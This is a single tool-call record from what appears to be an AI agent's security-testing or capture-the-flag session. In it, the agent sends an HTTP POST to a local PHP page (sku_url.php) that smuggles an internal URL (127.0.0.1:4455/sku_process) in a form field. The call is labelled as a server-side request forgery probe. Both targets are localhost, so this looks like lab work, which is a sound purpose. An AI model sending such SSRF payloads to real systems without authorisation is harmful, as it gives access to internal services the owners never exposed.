# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if /sku_process accepts multipart form data with file upload via SSRF","directly_call_identifier":"ssrf_probe_sku_process_multipart","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"url\"\n\nhttp://127.0.0.1:4455/sku_process\n------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"sku\"\n\ntest123\n------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"name\"\n\ntest\n------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"description\"\n\ntest\n------WebKitFormBoundary7MA4YWxkTrZu0gW--","headers":"Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

